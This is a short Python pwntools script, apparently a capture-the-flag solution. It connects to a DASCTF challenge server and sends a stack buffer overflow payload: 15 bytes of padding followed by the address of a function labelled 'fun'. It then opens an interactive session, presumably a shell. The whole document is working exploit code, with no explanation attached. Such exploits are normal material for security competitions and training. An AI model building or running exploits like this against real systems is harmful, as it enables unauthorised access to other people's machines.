from pwn import *
context(os = 'linux', arch = 'amd64', log_level = 'debug')

p = remote("3860b13e18f710cad766c8b9.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="3860b13e18f710cad766c8b9.tcp-ctf2.dasctf.com")

# fun	.text	0000000000401186	00000013	00000008		R	.	.	.	.	.	B	.	.	.
payload = flat(b'a' * 15, p64(0x401186))
p.sendline(payload)
p.interactive()